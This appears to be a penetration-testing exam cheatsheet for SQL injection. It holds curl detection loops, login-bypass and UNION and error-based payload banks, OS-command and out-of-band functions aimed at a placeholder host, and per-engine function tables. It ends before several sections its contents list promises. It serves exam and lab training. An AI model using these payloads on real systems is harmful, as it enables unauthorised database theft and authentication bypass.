# 📜 Phase 3 Cheatsheet: Fallbacks and Variants

**Primary playbook:** [🧭 phase-walkthrough.md](<./🧭 phase-walkthrough.md>). Use this file when a walkthrough payload fails, the content-type differs, or you need a longer per-engine list, a manual fallback, or a flag reference. Section names match the walkthrough's **If it fails** lines. Worked, line-by-line solutions for each technique are in [🧪 LABS/SQLi.md](<./🧪 LABS/SQLi.md>).

Placeholders follow the walkthrough: `<URL>`, `<PARAM>`, `<ENGINE>`, `<N>`, `<DB>`, `<TABLE>`, `<COLUMN>`, `<REQ_FILE>`, `<SCHEME>`, `<VHOST>`, `<COOKIE>`, `<PROXY>`. Kali has no internet, so sqlmap's own data and tamper scripts are what you have — nothing here needs an external payload repository.

⚠️ marks a tool I could not confirm as preinstalled on your exam image. Test it once in the drill; if missing, use the curl/Burp fallback next to it, never install.

This file also holds the deep reference material the walkthrough is too short for: every built-in function worth knowing across the five engines, the system/application tables those functions read from, and the extraction/parsing patterns and PortSwigger-lab-pattern techniques that don't fit a one-line payload bank.

---

## Table of contents

- [Detection probe variants](#detection-probe-variants)
- [Login bypass payload bank](#login-bypass-payload-bank)
- [DB engine fingerprint reference](#db-engine-fingerprint-reference)
- [Built-in functions and operators](#built-in-functions-and-operators)
  - [String functions](#string-functions)
  - [Numeric and math functions](#numeric-and-math-functions)
  - [Date and time functions](#date-and-time-functions)
  - [Conditional and null-handling functions](#conditional-and-null-handling-functions)
  - [Type conversion and casting](#type-conversion-and-casting)
  - [Aggregate and string-aggregation functions](#aggregate-and-string-aggregation-functions)
  - [System and metadata functions](#system-and-metadata-functions)
  - [Bitwise and logical operators](#bitwise-and-logical-operators)
  - [Encoding, hashing and encryption functions](#encoding-hashing-and-encryption-functions)
  - [File and OS interaction functions](#file-and-os-interaction-functions)
  - [Network and out-of-band functions](#network-and-out-of-band-functions)
  - [JSON and XML functions](#json-and-xml-functions)
- [Common tables and columns reference](#common-tables-and-columns-reference)
  - [System catalogs per engine](#system-catalogs-per-engine)
  - [Common application tables and columns](#common-application-tables-and-columns)
- [Union payload bank](#union-payload-bank)
- [Error-based payload bank](#error-based-payload-bank)
- [Common parsing and extraction operations](#common-parsing-and-extraction-operations)
- [Blind boolean manual bank](#blind-boolean-manual-bank)
- [Blind time payload bank](#blind-time-payload-bank)
- [Time-based manual extraction](#time-based-manual-extraction)
- [Advanced techniques seen in PortSwigger labs](#advanced-techniques-seen-in-portswigger-labs)
  - [Second-order SQL injection](#second-order-sql-injection)
  - [Out-of-band exfiltration cookbook](#out-of-band-exfiltration-cookbook)
  - [Conditional error vs conditional response](#conditional-error-vs-conditional-response)
  - [Stacked queries](#stacked-queries)
  - [Filter and WAF bypass quick reference](#filter-and-waf-bypass-quick-reference)
- [sqlmap flag reference](#sqlmap-flag-reference)
- [NoSQL payload bank](#nosql-payload-bank)
- [Tool fallbacks](#tool-fallbacks)
- [Reading output](#reading-output)

---

## Detection probe variants

```bash
# POST body, form-encoded, one field at a time
curl -sk -o /tmp/t.html --data-urlencode "<PARAM>=1' AND '1'='1" "<SCHEME>://<VHOST>/<URL>"
curl -sk -o /tmp/f.html --data-urlencode "<PARAM>=1' AND '1'='2" "<SCHEME>://<VHOST>/<URL>"
diff /tmp/t.html /tmp/f.html

# JSON body (jq keeps the quoting correct)
echo '{"<PARAM>":"1"}' | jq '.["<PARAM>"]="1'"'"' AND '"'"'1'"'"'='"'"'1"' | curl -sk -X POST "<SCHEME>://<VHOST>/<URL>" -H "Content-Type: application/json" -d @- -o /tmp/t.html

# XML body
curl -sk -X POST "<SCHEME>://<VHOST>/<URL>" -H "Content-Type: application/xml" --data "<root><PARAM>1' AND '1'='1</PARAM></root>" -o /tmp/t.html

# Multipart form
curl -sk -F "<PARAM>=1' AND '1'='1" "<SCHEME>://<VHOST>/<URL>" -o /tmp/t.html

# Headers and cookies, one at a time
for h in "User-Agent" "Referer" "X-Forwarded-For"; do curl -sk "<SCHEME>://<VHOST>/<URL>" -H "$h: 1' AND '1'='1" -o /tmp/t.html -w "%{size_download}\n"; done
curl -sk "<SCHEME>://<VHOST>/<URL>" -b "<COOKIE>; tracking=1' AND '1'='1" -o /tmp/t.html

# Bulk sweep over a saved parameter list (one per line, from Phase 1 block J)
while read p; do
  s1=$(curl -sk -o /dev/null -w "%{size_download}" --data-urlencode "$p=1' AND '1'='1" -G "<SCHEME>://<VHOST>/<URL>")
  s2=$(curl -sk -o /dev/null -w "%{size_download}" --data-urlencode "$p=1' AND '1'='2" -G "<SCHEME>://<VHOST>/<URL>")
  [ "$s1" != "$s2" ] && echo "$p: $s1 vs $s2 — candidate"
done < recon/params.txt
```

---

## Login bypass payload bank

```text
' OR '1'='1'-- -
' OR '1'='1'#
' OR '1'='1'/*
' OR 1=1-- -
' OR 1=1#
admin'-- -
admin'#
admin' OR '1'='1
") OR ("1"="1"-- -
' OR 'a'='a
'='
1' OR '1'='1' LIMIT 1-- -
```

Field combinations worth trying before giving up on a login form:

| Username | Password | Why |
|---|---|---|
| `' OR '1'='1'-- -` | anything | Comments out the password check entirely |
| `admin'-- -` | anything | Targets a known/guessed username, comments out the password check |
| `' OR 1=1 LIMIT 1-- -` | anything | Forces the query to return exactly one row when `LIMIT 1` without this errors |
| anything | `' OR '1'='1'-- -` | Some apps only parameterise the username, not the password |

---

## DB engine fingerprint reference

| Engine | Error signature | Comment | Concat | Version | Current DB | Table listing |
|---|---|---|---|---|---|---|
| MySQL / MariaDB | "You have an error in your SQL syntax" | `-- ` (trailing space), `#`, `/* */` | `CONCAT(a,b)` | `@@version`, `version()` | `database()` | `information_schema.tables` |
| MSSQL | "Unclosed quotation mark", "Incorrect syntax near" | `--`, `/* */` | `a + b` | `@@version` | `DB_NAME()` | `information_schema.tables` |
| PostgreSQL | "syntax error at or near" | `--`, `/* */` | `a \|\| b` | `version()` | `current_database()` | `information_schema.tables` |
| Oracle | `ORA-00933`, `ORA-01756`, `ORA-00942` | `--`, most queries need `FROM dual` | `a \|\| b` | `banner FROM v$version` | `ora_database_name` | `all_tables` / `all_tab_columns` |
| SQLite | "unrecognized token", `near "..."` | `--`, `/* */` | `a \|\| b` | `sqlite_version()` | file-based, no equivalent | `sqlite_master` |

**Engine-distinguishing probes**, when the error text alone is ambiguous:

```text
' AND '1'='1                 (works everywhere — baseline only)
' AND 1=1-- -                 (MySQL/MSSQL/PostgreSQL/SQLite; Oracle needs FROM dual on most queries)
' UNION SELECT NULL FROM dual-- -    (200/renders only on Oracle)
' AND @@version-- -           (MySQL/MSSQL-specific variable, errors elsewhere)
' AND 1=1::int-- -             (PostgreSQL-specific cast syntax)
```

---

## Built-in functions and operators

Everything below assumes the five engines this phase cares about: **MySQL/MariaDB**, **SQL Server (MSSQL)**, **PostgreSQL**, **Oracle**, **SQLite**. Use this once you know the engine (block D) and need the right verb for it — not to memorise up front. "Not built in" means there genuinely is no SQL-level function, not that the name differs.

### String functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Concatenate | `CONCAT(a,b)` | `a + b` / `CONCAT(a,b)` | `a \|\| b` | `a \|\| b` | `a \|\| b` |
| Concatenate with separator | `CONCAT_WS(sep,a,b)` | `CONCAT_WS(sep,a,b)` (2017+) | `CONCAT_WS(sep,a,b)` | build with `\|\|` | build with `\|\|` |
| Substring | `SUBSTRING(s,start,len)` / `SUBSTR(s,start,len)` | `SUBSTRING(s,start,len)` | `SUBSTRING(s FROM start FOR len)` / `SUBSTR(s,start,len)` | `SUBSTR(s,start,len)` | `substr(s,start,len)` |
| Length | `LENGTH(s)` (bytes) / `CHAR_LENGTH(s)` | `LEN(s)` | `LENGTH(s)` | `LENGTH(s)` | `length(s)` |
| Uppercase / lowercase | `UPPER(s)` / `LOWER(s)` | `UPPER(s)` / `LOWER(s)` | `UPPER(s)` / `LOWER(s)` | `UPPER(s)` / `LOWER(s)` | `upper(s)` / `lower(s)` |
| Trim both sides | `TRIM(s)` | `TRIM(s)` (2017+), else `LTRIM(RTRIM(s))` | `TRIM(s)` | `TRIM(s)` | `trim(s)` |
| Replace | `REPLACE(s,from,to)` | `REPLACE(s,from,to)` | `REPLACE(s,from,to)` | `REPLACE(s,from,to)` | `replace(s,from,to)` |
| Reverse | `REVERSE(s)` | `REVERSE(s)` | `REVERSE(s)` | not built in | not built in |
| Left-pad / right-pad | `LPAD(s,len,pad)` / `RPAD(s,len,pad)` | not built in — emulate `REPLICATE(pad,n)+s` | `LPAD(s,len,pad)` / `RPAD(s,len,pad)` | `LPAD(s,len,pad)` / `RPAD(s,len,pad)` | not built in |
| Position of substring | `LOCATE(sub,s)` / `INSTR(s,sub)` | `CHARINDEX(sub,s)` | `POSITION(sub IN s)` / `STRPOS(s,sub)` | `INSTR(s,sub)` | `instr(s,sub)` |
| Char from code point | `CHAR(code)` | `CHAR(code)` | `CHR(code)` | `CHR(code)` | `char(code)` |
| Code point of first char | `ASCII(s)` | `ASCII(s)` | `ASCII(s)` | `ASCII(s)` | `unicode(s)` |
| Repeat a string n times | `REPEAT(s,n)` | `REPLICATE(s,n)` | `REPEAT(s,n)` | not built in — `LPAD('',n*LENGTH(s),s)` | not built in — `replace(hex(zeroblob(n)),'00',s)` |
| Nth delimited token | `SUBSTRING_INDEX(s,delim,n)` | `STRING_SPLIT(s,delim)` (2016+; `ordinal` column added 2022) | `SPLIT_PART(s,delim,n)` | `REGEXP_SUBSTR(s,'[^delim]+',1,n)` | not built in — recursive CTE or `json_each` |
| Printf-style formatting | `FORMAT(n,decimals)` | `FORMAT(value,'format')` | `TO_CHAR(value,'format')` | `TO_CHAR(value,'format')` | `printf(fmt,...)` / `format(fmt,...)` (3.38+) |

### Numeric and math functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Absolute value | `ABS(n)` | `ABS(n)` | `ABS(n)` | `ABS(n)` | `abs(n)` |
| Round | `ROUND(n,d)` | `ROUND(n,d)` | `ROUND(n,d)` | `ROUND(n,d)` | `round(n,d)` |
| Ceiling | `CEIL(n)` / `CEILING(n)` | `CEILING(n)` | `CEIL(n)` / `CEILING(n)` | `CEIL(n)` | `ceil(n)` (needs the math extension, 3.35+) |
| Floor | `FLOOR(n)` | `FLOOR(n)` | `FLOOR(n)` | `FLOOR(n)` | `floor(n)` (math extension) |
| Power | `POW(n,p)` / `POWER(n,p)` | `POWER(n,p)` | `POWER(n,p)` | `POWER(n,p)` | `pow(n,p)` (math extension) |
| Square root | `SQRT(n)` | `SQRT(n)` | `SQRT(n)` | `SQRT(n)` | `sqrt(n)` (math extension) |
| Modulo | `MOD(a,b)` / `a % b` | `a % b` | `a % b` / `MOD(a,b)` | `MOD(a,b)` — no `%` operator | `a % b` |
| Sign | `SIGN(n)` | `SIGN(n)` | `SIGN(n)` | `SIGN(n)` | `sign(n)` (math extension) |
| Random value | `RAND()` | `RAND()` | `RANDOM()` | `DBMS_RANDOM.VALUE` | `random()` |
| Truncate (no rounding) | `TRUNCATE(n,d)` | `ROUND(n,d,1)` | `TRUNC(n,d)` | `TRUNC(n,d)` | `trunc(n)` (math extension) / `CAST(n AS INTEGER)` |

### Date and time functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Current date/time | `NOW()` | `GETDATE()` / `SYSDATETIME()` | `NOW()` / `CURRENT_TIMESTAMP` | `SYSDATE` / `SYSTIMESTAMP` | `datetime('now')` |
| Add an interval | `DATE_ADD(d,INTERVAL n unit)` | `DATEADD(unit,n,d)` | `d + INTERVAL 'n unit'` | `d + n` (days) / `d + NUMTODSINTERVAL(n,'unit')` | `datetime(d,'+n unit')` |
| Difference between dates | `DATEDIFF(d1,d2)` | `DATEDIFF(unit,d1,d2)` | `d1 - d2` / `AGE(d1,d2)` | `d1 - d2` (days, numeric) | `julianday(d1) - julianday(d2)` |
| Format as string | `DATE_FORMAT(d,'%Y-%m-%d')` | `FORMAT(d,'yyyy-MM-dd')` / `CONVERT(varchar,d,120)` | `TO_CHAR(d,'YYYY-MM-DD')` | `TO_CHAR(d,'YYYY-MM-DD')` | `strftime('%Y-%m-%d',d)` |
| Extract a part (year/month/day) | `YEAR(d)` / `EXTRACT(YEAR FROM d)` | `DATEPART(year,d)` / `YEAR(d)` | `EXTRACT(YEAR FROM d)` | `EXTRACT(YEAR FROM d)` | `strftime('%Y',d)` |
| Parse a string to a date | `STR_TO_DATE(s,'%Y-%m-%d')` | `CONVERT(date,s,style)` / `CAST(s AS date)` | `TO_DATE(s,'YYYY-MM-DD')` | `TO_DATE(s,'YYYY-MM-DD')` | `date(s)` |

### Conditional and null-handling functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Inline if/then/else | `IF(cond,a,b)` | `IIF(cond,a,b)` (2012+) | not built in — use `CASE` | not built in — use `CASE` or `DECODE` | `IIF(cond,a,b)` (3.32+) |
| Multi-branch | `CASE WHEN ... THEN ... ELSE ... END` | `CASE WHEN ... THEN ... ELSE ... END` | `CASE WHEN ... THEN ... ELSE ... END` | `CASE WHEN ... THEN ... ELSE ... END` | `CASE WHEN ... THEN ... ELSE ... END` |
| Legacy multi-value match | — | — | — | `DECODE(expr,val1,res1,val2,res2,...,default)` | — |
| First non-null | `COALESCE(a,b,...)` / `IFNULL(a,b)` | `COALESCE(a,b,...)` / `ISNULL(a,b)` | `COALESCE(a,b,...)` | `COALESCE(a,b,...)` / `NVL(a,b)` / `NVL2(a,b,c)` | `COALESCE(a,b,...)` / `IFNULL(a,b)` |
| Null if equal | `NULLIF(a,b)` | `NULLIF(a,b)` | `NULLIF(a,b)` | `NULLIF(a,b)` | `NULLIF(a,b)` |
| Null check | `x IS NULL` / `IS NOT NULL` | `x IS NULL` / `IS NOT NULL` | `x IS NULL` / `IS NOT NULL` | `x IS NULL` / `IS NOT NULL` | `x IS NULL` / `IS NOT NULL` |

### Type conversion and casting

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Generic cast | `CAST(x AS type)` | `CAST(x AS type)` / `CONVERT(type,x,[style])` | `CAST(x AS type)` / `x::type` | `CAST(x AS type)` | `CAST(x AS type)` |
| String to number | `CAST(x AS SIGNED)` | `CAST(x AS INT)` | `CAST(x AS INTEGER)` | `TO_NUMBER(x)` | `CAST(x AS INTEGER)` (type affinity is loose — may not error) |
| Number to string | `CAST(x AS CHAR)` | `CAST(x AS VARCHAR)` | `CAST(x AS TEXT)` | `TO_CHAR(x)` | `CAST(x AS TEXT)` |
| Date style/format conversion | see *Date and time functions* | `CONVERT(type,x,style)` — the style code controls the output format | `TO_CHAR` / `TO_DATE` | `TO_CHAR` / `TO_DATE` | `strftime` |

⚠ SQLite's dynamic typing (type affinity) means a bad cast often silently coerces instead of erroring — the error-based "force a type mismatch" trick is far less reliable there than on the other four.

### Aggregate and string-aggregation functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Count / sum / avg / min / max | `COUNT()` `SUM()` `AVG()` `MIN()` `MAX()` | `COUNT()` `SUM()` `AVG()` `MIN()` `MAX()` | `COUNT()` `SUM()` `AVG()` `MIN()` `MAX()` | `COUNT()` `SUM()` `AVG()` `MIN()` `MAX()` | `COUNT()` `SUM()` `AVG()` `MIN()` `MAX()` |
| Concatenate every row into one string | `GROUP_CONCAT(col SEPARATOR ',')` | `STRING_AGG(col,',')` (2017+); pre-2017: `SELECT col+',' FROM t FOR XML PATH('')` | `STRING_AGG(col,',')` | `LISTAGG(col,',') WITHIN GROUP (ORDER BY col)` (11gR2+) | `group_concat(col,',')` |
| Aggregate into an array/JSON | `JSON_ARRAYAGG(col)` (5.7.22+) | `STRING_AGG` / `FOR JSON PATH` | `ARRAY_AGG(col)` / `JSON_AGG(col)` | `JSON_ARRAYAGG(col)` (12c+) | `json_group_array(col)` (JSON1 extension) |

### System and metadata functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Engine version | `VERSION()` / `@@version` | `@@VERSION` | `version()` | `banner FROM v$version` | `sqlite_version()` |
| Current database/schema | `DATABASE()` / `SCHEMA()` | `DB_NAME()` | `current_database()` | `SYS_CONTEXT('USERENV','DB_NAME')` | file-based — no equivalent |
| Current user | `CURRENT_USER()` / `USER()` | `CURRENT_USER` / `USER_NAME()` | `current_user` / `session_user` | `USER` (pseudo-column) / `SYS_CONTEXT('USERENV','SESSION_USER')` | no equivalent |
| Host / server name | `@@hostname` | `@@SERVERNAME` / `HOST_NAME()` | `inet_server_addr()` | `UTL_INADDR.GET_HOST_NAME` | no equivalent |
| Data directory / install path | `@@datadir` | `SERVERPROPERTY('InstanceDefaultDataPath')` | `current_setting('data_directory')` (needs privilege) | not exposed in a single call | the attached db file path — `PRAGMA database_list` |

### Bitwise and logical operators

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Logical AND / OR / NOT | `AND` `OR` `NOT` | `AND` `OR` `NOT` | `AND` `OR` `NOT` | `AND` `OR` `NOT` | `AND` `OR` `NOT` |
| Logical XOR | `XOR` | emulate `(a OR b) AND NOT (a AND b)` | same emulation | same emulation | same emulation |
| Bitwise AND / OR / XOR / NOT | `&` `\|` `^` `~` | `&` `\|` `^` `~` | `&` `\|` `#` (xor) `~` | `BITAND(a,b)` only — OR is `a+b-BITAND(a,b)`, XOR is `a+b-2*BITAND(a,b)` | `&` `\|` `~` — no native XOR, emulate `(a\|b)-(a&b)` |
| Left/right shift | `<<` `>>` | not built in (pre-2022) | `<<` `>>` | not built in | `<<` `>>` |

⚠ MySQL's `&&`/`\|\|` only mean logical AND/OR when `PIPES_AS_CONCAT` is off (the default) — if it's on, `\|\|` concatenates instead, which is exactly the ambiguity the walkthrough's engine-fingerprint note warns about.

### Encoding, hashing and encryption functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| MD5 | `MD5(s)` | `HASHBYTES('MD5',s)` | `MD5(s)` / `digest(s,'md5')` (pgcrypto) | `STANDARD_HASH(s,'MD5')` (12c+) / `DBMS_CRYPTO.HASH` | not built in |
| SHA-family | `SHA1(s)` / `SHA2(s,256)` | `HASHBYTES('SHA2_256',s)` | `digest(s,'sha256')` (pgcrypto) | `STANDARD_HASH(s,'SHA256')` | not built in |
| Hex encode | `HEX(s)` | `CONVERT(VARCHAR(MAX),CONVERT(VARBINARY(MAX),s),2)` | `ENCODE(s::bytea,'hex')` | `RAWTOHEX(UTL_RAW.CAST_TO_RAW(s))` | `hex(s)` |
| Hex decode | `UNHEX(s)` | `CONVERT(VARCHAR,CONVERT(VARBINARY,s,2))` | `DECODE(s,'hex')` | `UTL_RAW.CAST_TO_VARCHAR2(HEXTORAW(s))` | `unhex(s)` (3.41+) |
| Base64 encode | `TO_BASE64(s)` | not built in natively | `ENCODE(s::bytea,'base64')` | `UTL_RAW.CAST_TO_VARCHAR2(UTL_ENCODE.BASE64_ENCODE(UTL_RAW.CAST_TO_RAW(s)))` | not built in |
| Base64 decode | `FROM_BASE64(s)` | not built in natively | `DECODE(s,'base64')` | `UTL_RAW.CAST_TO_VARCHAR2(UTL_ENCODE.BASE64_DECODE(UTL_RAW.CAST_TO_RAW(s)))` | not built in |

### File and OS interaction functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Read a file | `LOAD_FILE('/path')` (needs `FILE` privilege, `secure_file_priv` permitting) | `OPENROWSET(BULK '/path', SINGLE_CLOB) AS x` | `pg_read_file('path')` (needs superuser) | `UTL_FILE` package (needs a `DIRECTORY` object + grant) | not built in |
| Write / dump query output | `SELECT ... INTO OUTFILE '/path'` (needs `FILE` privilege) | `BCP` utility, or `xp_cmdshell` | `COPY (SELECT ...) TO 'path'` (needs superuser or `pg_write_server_files`) | `UTL_FILE.PUT_LINE` (needs `DIRECTORY` + grant) | not built in |
| Execute an OS command | not built in (needs a UDF, rarely present) | `xp_cmdshell('cmd')` (disabled by default — `sp_configure 'xp_cmdshell',1; RECONFIGURE;` needs `sysadmin`) | `COPY table FROM PROGRAM 'cmd'` (needs superuser) | `DBMS_SCHEDULER` job, or a Java stored procedure (needs elevated privilege) | not built in |

⚠ Every row above needs privileges well beyond a typical web-app DB account. They matter when a question explicitly asks about command execution through SQLi, or when the OOB cookbook below needs a read/write primitive — not as a routine extraction path.

### Network and out-of-band functions

| What it does | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Trigger a DNS/SMB lookup | `LOAD_FILE('\\\\<host>\\share')` (Windows-hosted only, needs `FILE`) | `xp_dirtree('\\<host>\share')` / `xp_fileexist(...)` | `COPY ... TO/FROM PROGRAM 'nslookup <host>'` (needs superuser) | `UTL_INADDR.GET_HOST_ADDRESS('<host>')` | not available |
| Make an outbound HTTP(S) request | not available | not available without `xp_cmdshell`/CLR | not available without an extension | `UTL_HTTP.REQUEST('http://<host>/')` (needs a network ACL grant on 11g+) | not available |
| Connect out to another database | not available | `OPENROWSET`/linked servers (admin-configured) | `dblink_connect('host=<host> ...')` (needs the `dblink` extension) | `UTL_TCP` / database links (admin-configured) | not available |

This table is where a value you can't see any other way — the walkthrough's OOB last resort — actually gets read. See *Out-of-band exfiltration cookbook* below for the full payload per engine.

### JSON and XML functions

| Operation | MySQL / MariaDB | SQL Server | PostgreSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Extract a JSON field | `JSON_EXTRACT(doc,'$.key')` / `doc->'$.key'` / `doc->>'$.key'` | `JSON_VALUE(doc,'$.key')` (2016+) | `doc->>'key'` (jsonb) | `JSON_VALUE(doc,'$.key')` (12c+) | `json_extract(doc,'$.key')` (JSON1 extension) |
| Build an XML/text dump of a query | — | `SELECT ... FOR XML PATH('')` (also the pre-2017 concatenation trick, see *Aggregate* above) | — | `DBMS_XMLGEN.GETXML('SELECT ...')` — converts an arbitrary query's result into one XML/CLOB value, a handy alternative read channel when UNION/error don't fit | — |

---

## Common tables and columns reference

### System catalogs per engine

The schema-discovery queries in the Union and sqlmap sections pull from these. Match the catalog to the engine fingerprinted in block D.

| Engine | Tables catalog | Columns catalog | Databases/schemas catalog | Users/privileges catalog |
|---|---|---|---|---|
| MySQL / MariaDB | `information_schema.tables` (`table_schema`, `table_name`, `table_type`) | `information_schema.columns` (`table_schema`, `table_name`, `column_name`, `data_type`, `ordinal_position`) | `information_schema.schemata` (`schema_name`) | `mysql.user` (`User`, `Host`, `authentication_string` — `Password` on MySQL < 5.7.6/older MariaDB) |
| SQL Server | `sys.tables` (`name`, `object_id`, `schema_id`) / `information_schema.tables` | `sys.columns` (`name`, `object_id`, `column_id`) / `information_schema.columns` | `sys.databases` (`name`) | `sys.sql_logins` (`name`, `password_hash`) / `sys.database_principals` (`name`, `type_desc`) — needs `securityadmin`/`sysadmin` to actually see rows |
| PostgreSQL | `information_schema.tables` / `pg_catalog.pg_tables` (`schemaname`, `tablename`) | `information_schema.columns` | `pg_catalog.pg_database` (`datname`) | `pg_catalog.pg_shadow` (`usename`, `passwd` — superuser only, `passwd` is `NULL` for everyone else) / `pg_roles` (`rolname`) |
| Oracle | `all_tables` (`owner`, `table_name`) / `user_tables` (current schema only) | `all_tab_columns` (`owner`, `table_name`, `column_name`, `data_type`, `column_id`) | no separate concept — one instance is one database; use `SYS_CONTEXT('USERENV','DB_NAME')` | `all_users` (`username`, `created`) / `dba_users` (needs the `DBA` role; modern Oracle keeps real password verifiers out of this view) |
| SQLite | `sqlite_master` (`type`, `name`, `tbl_name`, `rootpage`, `sql`) — `sql` holds the full `CREATE TABLE` text, every column in one read | `pragma_table_info('<table>')` (`cid`, `name`, `type`, `notnull`, `dflt_value`, `pk`) | no separate concept — one file is one database | no separate concept — SQLite has no users/privileges |

⚠ Oracle and SQL Server identifiers are frequently stored uppercase; match case in a `WHERE table_name='<TABLE>'` filter, or wrap both sides in `UPPER()`.

### Common application tables and columns

Naming conventions, not guarantees — confirm every one of these with the schema-discovery queries in the Union/Error sections before assuming it exists.

| Likely table name(s) | Likely columns | Where it shows up |
|---|---|---|
| `users` / `accounts` / `member` / `tbl_users` | `id`, `username`/`user_name`/`login`/`email`, `password`/`passwd`/`pass_hash`, `role`/`is_admin`/`user_type` | Login forms, "find the admin's password" questions |
| `products` / `items` / `catalog` | `id`, `name`, `description`, `price`, `category_id` | Search boxes — the classic UNION practice target |
| `orders` / `tracking` / `invoices` | `id`, `user_id`, `product_id`, `status`, `tracking_number` | Order-tracking endpoints |
| `comments` / `posts` / `articles` / `blog` | `id`, `author`/`user_id`, `title`, `body`/`content`, `created_at` | Blog/CMS-style targets |
| `sessions` | `id`, `user_id`, `token`/`session_id`, `expires_at` | Session-handling questions adjacent to this phase |
| `config` / `settings` / `options` | `key`/`option_name`, `value`/`option_value` | Application configuration disclosure |
| `flags` / `secrets` | `id`, `flag`/`value` | Drill/CTF-style targets — not typical of a real app |
| `wp_users` / `wp_options` / `wp_posts` (WordPress) | `wp_users`: `ID`, `user_login`, `user_pass`, `user_email` · `wp_options`: `option_name`, `option_value` · `wp_posts`: `ID`, `post_title`, `post_content` | Only if Phase 1 already fingerprinted a WordPress install |

---

## Union payload bank

```text
-- Column count, binary search instead of counting up one by one
' ORDER BY 10-- -      (too high → error/diff, halve it)
' ORDER BY 5-- -
' ORDER BY 7-- -        (narrow down to the exact count <N>)

-- Version / banner, once <N> and the text column are known
' UNION SELECT NULL,@@version,NULL-- -                                           (MySQL/MSSQL)
' UNION SELECT NULL,version(),NULL-- -                                            (PostgreSQL)
' UNION SELECT NULL,sqlite_version(),NULL-- -                                     (SQLite)
' UNION SELECT NULL,banner,NULL FROM v$version-- -                                (Oracle)

-- Schema discovery, non-Oracle
' UNION SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_name='<TABLE>'-- -

-- Schema discovery, Oracle
' UNION SELECT NULL,table_name,NULL FROM all_tables-- -
' UNION SELECT NULL,column_name,NULL FROM all_tab_columns WHERE table_name='<TABLE>'-- -

-- Multiple values in one column
' UNION SELECT NULL,CONCAT(<COLUMN1>,0x3a,<COLUMN2>),NULL FROM <TABLE>-- -                  (MySQL, 0x3a is a colon)
' UNION SELECT NULL,<COLUMN1>||':'||<COLUMN2>,NULL FROM <TABLE>-- -                          (PostgreSQL/Oracle/SQLite)
' UNION SELECT NULL,<COLUMN1>+':'+<COLUMN2>,NULL FROM <TABLE>-- -                            (MSSQL)

-- All rows of a table concatenated into one response (small tables only)
' UNION SELECT NULL,GROUP_CONCAT(<COLUMN> SEPARATOR 0x0a),NULL FROM <TABLE>-- -              (MySQL)
' UNION SELECT NULL,STRING_AGG(<COLUMN>, chr(10)),NULL FROM <TABLE>-- -                       (PostgreSQL)

-- Pagination when a result has too many rows for one page
' UNION SELECT NULL,<COLUMN>,NULL FROM <TABLE> LIMIT 1 OFFSET <N>-- -                        (MySQL/PostgreSQL)
' UNION SELECT NULL,<COLUMN>,NULL FROM (SELECT ROW_NUMBER() OVER (ORDER BY (SELECT NULL)) rn,<COLUMN> FROM <TABLE>) t WHERE rn=<N>-- -   (MSSQL)
' UNION SELECT NULL,<COLUMN>,NULL FROM (SELECT <COLUMN>,ROWNUM rn FROM <TABLE>) WHERE rn=<N>-- -   (Oracle)
```

---

## Error-based payload bank

```text
-- MySQL: XPath functions force the subquery result into the error text
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -
' AND updatexml(1,concat(0x7e,(SELECT table_name FROM information_schema.tables LIMIT 1)),1)-- -
' AND (SELECT 1 FROM (SELECT COUNT(*),concat((SELECT @@version),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -   (double-query, when extractvalue is patched)

-- MSSQL: type conversion forces the value into the error
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))-- -

-- PostgreSQL: cast forces the value into the error
' AND 1=CAST((SELECT version()) AS int)-- -
' AND 1=CAST((SELECT table_name FROM information_schema.tables LIMIT 1) AS int)-- -

-- Narrowing a truncated value
' AND extractvalue(1,concat(0x7e,SUBSTRING((SELECT @@version),1,30)))-- -
' AND extractvalue(1,concat(0x7e,SUBSTRING((SELECT @@version),31,30)))-- -
```

---

## Common parsing and extraction operations

Practical recipes that combine the functions above — this is the "how do I actually get the value out" layer, once Union, error-based or blind has given you a channel.

```text
-- Read only the first N characters (e.g. a value longer than the visible field)
SUBSTRING(<value>,1,20)             MySQL / SQL Server / PostgreSQL
SUBSTR(<value>,1,20)                Oracle / SQLite

-- Slide the window across a long value (error-based truncation)
SUBSTRING(<value>,21,20)            second chunk, MySQL/SQL Server/PostgreSQL
SUBSTR(<value>,21,20)               second chunk, Oracle/SQLite

-- Compare one character at a time (blind extraction bank below)
ASCII(SUBSTRING(<value>,<pos>,1))   MySQL / SQL Server / PostgreSQL
ASCII(SUBSTR(<value>,<pos>,1))      Oracle
unicode(substr(<value>,<pos>,1))    SQLite — ASCII()/CHAR() do not exist, unicode()/char() do

-- Build a literal without a single quote in it (filter bypass, or just messy nested quoting)
0x61646d696e                                              MySQL/SQL Server — hex literal, usable directly as a string
SELECT CONVERT(varchar,0x61646d696e)                      SQL Server — explicit conversion if the implicit form errors
decode('61646d696e','hex')::text                          PostgreSQL — no implicit hex literal
UTL_RAW.CAST_TO_VARCHAR2(HEXTORAW('61646d696e'))          Oracle
X'61646d696e'                                             SQLite — blob literal

